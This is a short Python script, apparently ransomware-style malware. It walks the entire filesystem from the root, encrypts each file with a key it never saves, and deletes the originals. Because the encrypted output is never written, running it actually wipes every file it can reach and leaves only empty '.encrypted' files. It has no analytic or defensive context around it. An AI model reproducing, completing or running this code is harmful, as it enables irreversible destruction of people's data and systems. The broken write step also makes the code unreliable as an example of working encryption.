import os
from cryptography.fernet import Fernet

def ejecutar():

    key = Fernet.generate_key()
    fernet = Fernet(key)

    for dirpath, dirnames, filenames in os.walk('/'):
        for filename in filenames:
            filepath = os.path.join(dirpath, filename)
            try:
                with open(filepath, 'rb') as f:
                    data = f.read()


                encrypted_data = fernet.encrypt(data)
                with open(filepath + '.encrypted', 'wb') as ef:
                    print(f'File{filepath} encrypted successfully' )

                os.remove(filepath)

            except Exception as e:
                print(f'Error encrypting file {filepath}: {e}')

if __name__ == "__main__":
    ejecutar()